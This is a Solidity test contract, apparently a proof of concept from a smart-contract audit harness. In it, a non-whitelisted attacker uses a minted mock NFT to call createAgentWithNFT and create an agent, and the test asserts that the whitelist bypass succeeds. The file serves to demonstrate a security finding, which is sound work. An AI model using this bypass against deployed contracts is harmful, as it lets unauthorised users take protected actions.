// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 4242;
        nft.mint(attacker, tokenId);

        // Admin configures the NFT contract used by createAgentWithNFT.
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("bypass-project-l15");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Status.Pickup == 2: the non-whitelisted attacker successfully created an agent.
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "agent was not created");
    }
}
